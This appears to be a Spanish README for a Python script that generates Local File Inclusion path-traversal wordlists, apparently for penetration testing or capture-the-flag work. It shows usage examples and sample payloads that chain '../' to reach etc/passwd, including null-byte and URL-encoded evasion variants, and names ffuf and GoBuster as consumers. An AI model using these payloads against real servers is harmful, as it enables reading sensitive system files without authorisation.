Este *script* de Python está diseñado para automatizar la creación de diccionarios de ataque (wordlists) para probar vulnerabilidades de **Inclusión de Archivos Locales (LFI)** que requieren la técnica de *Path Traversal* (`../`).

-----

## 🛠️ Requisitos

  * **Python 3.x**

-----

## 🚀 Uso

Ejecuta el script desde la terminal y usa el argumento `-h` o `--help` para ver todas las opciones disponibles:

```bash
python3 lfi_generator.py -h
```

### Argumentos Obligatorios

| Opción | Argumento | Descripción | Ejemplo |
| :--- | :--- | :--- | :--- |
| `-d` | `--depth` | **Máxima profundidad** de `../` a generar. | `-d 15` |

### Argumentos Opcionales

| Opción | Argumento | Descripción | Por defecto |
| :--- | :--- | :--- | :--- |
| `-f` | `--file` | Archivo sensible a anexar a cada *payload*. | `etc/passwd` |
| `-o` | `--output` | Ubicación de la carpeta donde guardar el diccionario. | Directorio actual |

-----

## 💡 Ejemplos

### 1\. Generación Básica

Generar 20 niveles de `../` con el archivo por defecto (`etc/passwd`), guardando en la carpeta actual:

```bash
python3 lfi_generator.py -d 20
```

### 2\. Apuntando a la *Flag*

Generar 12 niveles de *traversal*, apuntando a un archivo específico (`flag.txt`), y guardar en `/tmp/payloads`:

```bash
python3 lfi_generator.py -d 12 -f var/www/html/flag.txt -o /tmp/payloads
```

### 3\. Ejemplo de *Payloads* Generados

El diccionario contendrá variaciones de cada nivel de profundidad, incluyendo técnicas de evasión como *encoding* y *null byte*:

```
../etc/passwd
../../etc/passwd
...
../../../../../../etc/passwd%00
%2e%2e%2f%2e%2e%2fetc/passwd
```

-----

## 🔍 Compatibilidad

El archivo generado puede ser usado directamente como *wordlist* con herramientas populares de *fuzzing* web como:

  * **ffuf**
  * **GoBuster** (modo `dir`)
